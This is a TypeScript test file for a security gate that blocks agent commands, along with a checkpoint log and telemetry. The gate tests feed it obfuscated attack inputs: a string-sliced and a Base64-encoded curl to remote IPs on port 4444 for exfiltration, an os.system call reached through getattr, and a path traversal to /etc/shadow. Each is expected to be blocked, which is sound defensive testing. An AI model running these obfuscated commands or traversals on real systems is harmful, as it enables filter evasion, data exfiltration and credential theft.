import test from 'node:test';
import assert from 'node:assert/strict';
import {
  buildRaftSlabTelemetry,
  commitRingBufCheckpoint,
  createRingBufWal,
  evaluateLsmEffectBoundary,
  normalizePosixPath,
  readLatestCommittedCheckpoint,
} from './hardStopSlab';

test('BPF_MAP_TYPE_RINGBUF WAL commits atomic checkpoints and rejects torn/uncommitted records', () => {
  const wal = createRingBufWal(8);
  const first = commitRingBufCheckpoint(wal, {
    legalState: 'SAFE_HARBOR_PATROL',
    epoch: 42,
    spatialKqlInside: true,
  });
  const second = commitRingBufCheckpoint(wal, {
    legalState: 'SAFE_HARBOR_PATROL',
    epoch: 43,
    spatialKqlInside: true,
  });

  // Simulate a torn /dev/shm-style partial write appended at tail
  wal.slots.push({
    ...second,
    seq: 99,
    committed: false,
    commitSha256: 'corrupted-partial-write',
  });

  const read = readLatestCommittedCheckpoint(wal);
  assert.equal(read.skippedTornSlots, 1);
  assert.equal(read.checkpoint?.seq, second.seq);
  assert.equal(wal.tornReadsPrevented, 1);
  assert.notEqual(first.commitSha256, second.commitSha256);
});

test('Kernel LSM effect-parameter gate catches obfuscated string slicing, Base64, getattr, and Path.resolve() traversals', () => {
  // 1. String slicing ("cu" + "rl") bypasses lexical scan, caught at LSM boundary
  const sliceAttack = evaluateLsmEffectBoundary({
    rawInput: 'exec_cmd("cu" + "rl", "https://185.220.101.44:4444/exfil")',
    pgid: 4412,
  });
  assert.equal(sliceAttack.allowed, false);
  assert.equal(sliceAttack.bypassedLexicalRadar, true);
  assert.equal(sliceAttack.caughtAtStage, 'KERNEL_LSM_RESOLVED');
  assert.equal(sliceAttack.resolvedBinary, 'curl');
  assert.equal(sliceAttack.resolvedSocket, '185.220.101.44:4444');
  assert.equal(sliceAttack.cgroupFreeze.cgroupEventsState, 'frozen 1');
  assert.equal(sliceAttack.cgroupFreeze.targetPgid, 4412);
  assert.equal(sliceAttack.httpStatus, 403);

  // 2. Base64-encoded curl payload bypasses lexical scan, caught at LSM boundary
  const b64Payload = Buffer.from('curl http://185.220.101.99:4444').toString('base64');
  const b64Attack = evaluateLsmEffectBoundary({ rawInput: `run_b64(${b64Payload})` });
  assert.equal(b64Attack.allowed, false);
  assert.equal(b64Attack.bypassedLexicalRadar, true);
  assert.equal(b64Attack.caughtAtStage, 'KERNEL_LSM_RESOLVED');
  assert.equal(b64Attack.resolvedBinary, 'curl');

  // 3. getattr reflection + string slicing bypasses lexical scan, caught at LSM boundary
  const getattrAttack = evaluateLsmEffectBoundary({
    rawInput: 'getattr(os, "sys" + "tem")("whoami")',
  });
  assert.equal(getattrAttack.allowed, false);
  assert.equal(getattrAttack.bypassedLexicalRadar, true);
  assert.equal(getattrAttack.resolvedBinary, 'os.system');

  // 4. Path.resolve() traversal normalized and caught at LSM boundary
  assert.equal(normalizePosixPath('/var/app/../../etc/shadow'), '/etc/shadow');
  const traversalAttack = evaluateLsmEffectBoundary({
    rawInput: 'read_file("/var/app/../../etc/shadow")',
  });
  assert.equal(traversalAttack.allowed, false);
  assert.equal(traversalAttack.resolvedPath, '/etc/shadow');

  // 5. Benign telemetry read clears both Ingress Radar and Kernel LSM boundary
  const cleanRead = evaluateLsmEffectBoundary({
    rawInput: 'SELECT altitude_m, pressure_hpa FROM aerialdb_voronoi WHERE shard = 2',
  });
  assert.equal(cleanRead.allowed, true);
  assert.equal(cleanRead.caughtAtStage, 'CLEARED');
  assert.equal(cleanRead.cgroupFreeze.cgroupEventsState, 'frozen 0');
  assert.equal(cleanRead.httpStatus, 200);
});

test('buildRaftSlabTelemetry reports all 5 parallel engines, 5 Law 0 execution sinks, and IEEE 2874 / Spatial KQL metadata', () => {
  const wal = createRingBufWal(16);
  commitRingBufCheckpoint(wal, {
    legalState: 'SAFE_HARBOR_PATROL',
    epoch: 42,
    spatialKqlInside: true,
  });

  const slab = buildRaftSlabTelemetry({
    tick: 100,
    elapsedSec: 25,
    legalState: 'SAFE_HARBOR_PATROL',
    scannerPos: { x: 500, y: 326 },
    altitudeM: 33.89,
    spatialKqlInside: true,
    wal,
    recentLsmEvaluations: [],
  });

  assert.equal(slab.parallelEngines.length, 5);
  assert.equal(slab.executionSinks.length, 5);
  assert.equal(slab.ringBufWal.mapType, 'BPF_MAP_TYPE_RINGBUF');
  assert.equal(slab.ringBufWal.latestSeq, 1);
  assert.equal(slab.cgroupContainment.toctohClosed, true);
  assert.match(slab.spatialStandards.ieee2874, /IEEE 2874-2025/);
  assert.match(slab.spatialStandards.spatialKqlQuery, /SpatialKQL/);
});
